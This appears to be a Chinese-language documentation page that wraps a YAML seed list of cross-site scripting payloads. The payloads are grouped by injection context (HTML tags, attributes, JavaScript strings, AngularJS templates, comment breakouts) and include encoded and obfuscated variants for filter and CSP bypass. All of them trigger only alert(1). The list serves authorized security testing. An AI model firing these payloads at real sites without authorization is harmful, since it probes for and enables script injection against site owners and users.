# XSS CSP 绕过与高级载荷

CSP 绕过、DOM sink 与编码变体载荷。

字段说明：`raw` 为载荷字符串，`ctx` 为适用上下文，`dbms` 为目标数据库，`indicator` 为响应命中特征，其余字段为上游分组的变体标注。载荷仅用于已授权目标，发送前先确认授权范围与影响预算。

```yaml
# XSS 高级 payload：CSP 绕过 / DOM sink / 编码变体
seeds:
  xss:
    html:
      - raw: "<img src=x onerror=alert(1)>"
        ctx: ["all"]
      - raw: "<svg onload=alert(1)>"
        ctx: ["all"]
      - raw: "<img src=x onerror=eval(atob('YWxlcnQoMSk='))>"
        ctx: ["all"]
      - raw: "<iframe srcdoc='<img src=x onerror=alert(1)>'></iframe>"
        ctx: ["all"]
      - raw: "<svg><animate onbegin=alert(1) attributeName=x dur=1s>"
        ctx: ["all"]
      - raw: "<svg><set attributeName=onmouseover onbegin=alert(1)>"
        ctx: ["all"]
      - raw: "<marquee onstart=alert(1)>"
        ctx: ["all"]
      - raw: "<body onpageshow=alert(1)>"
        ctx: ["all"]
      - raw: "<img src=x onerror=alert(1) onload=alert(2)>"
        ctx: ["all"]
      - raw: "<video><source onerror=alert(1)>"
        ctx: ["all"]
    attr:
      - raw: "\\\" autofocus onfocus=alert(1)//"
        ctx: ["all"]
      - raw: "\\\" onmouseover=alert(1)//"
        ctx: ["all"]
      - raw: "\\\" onerror=alert(1)//"
        ctx: ["all"]
      - raw: "javascript:alert(1)"
        ctx: ["all"]
      - raw: "jav&#x61;script:alert(1)"
        ctx: ["all"]
      - raw: "&#106;avascript:alert(1)"
        ctx: ["all"]
      - raw: "\\\" onpointerenter=alert(1)//"
        ctx: ["all"]
      - raw: "\\\" onanimationstart=alert(1)//"
        ctx: ["all"]
      - raw: "\\\" ontransitionend=alert(1)//"
        ctx: ["all"]
    js:
      - raw: "';alert(1)//"
        ctx: ["all"]
      - raw: "\\';alert(1);//"
        ctx: ["all"]
      - raw: "</script><script>alert(1)</script>"
        ctx: ["all"]
      - raw: "';eval(atob('YWxlcnQoMSk='));//"
        ctx: ["all"]
      - raw: "';new Function('al'+'ert(1)')();//"
        ctx: ["all"]
      - raw: "';top['al'%2b'ert'](1);//"
        ctx: ["all"]
      - raw: "';self['al'%2b'ert'](1);//"
        ctx: ["all"]
      - raw: "';window['al'+'ert'](1);//"
        ctx: ["all"]
    angular:
      - raw: "{{constructor.constructor('alert(1)')()}}"
        ctx: ["all"]
      - raw: "{{[].constructor.constructor('alert(1)')()}}"
        ctx: ["all"]
      - raw: "{{$eval.constructor('alert(1)')()}}"
        ctx: ["all"]
      - raw: "{{x=['a'];x.constructor.constructor('alert(1)')()}}"
        ctx: ["all"]
      - raw: "{{constructor.constructor('eval(atob(\\'YWxlcnQoMSk=\\'))')()}}"
        ctx: ["all"]
    comment:
      - raw: "--> <img src=x onerror=alert(1)>"
        ctx: ["all"]
      - raw: "--><script>alert(1)</script>"
        ctx: ["all"]
      - raw: "// --><img src=x onerror=alert(1)>"
        ctx: ["all"]
```

整理自 aimy-skill 的 `payload_seeds/xss_csp.yml`（MIT，Copyright (c) 2026 yangdada863）。原 YAML 内容未改动，仅包入 Markdown。来源与许可见 `docs/third-party/aimy-skill/`。
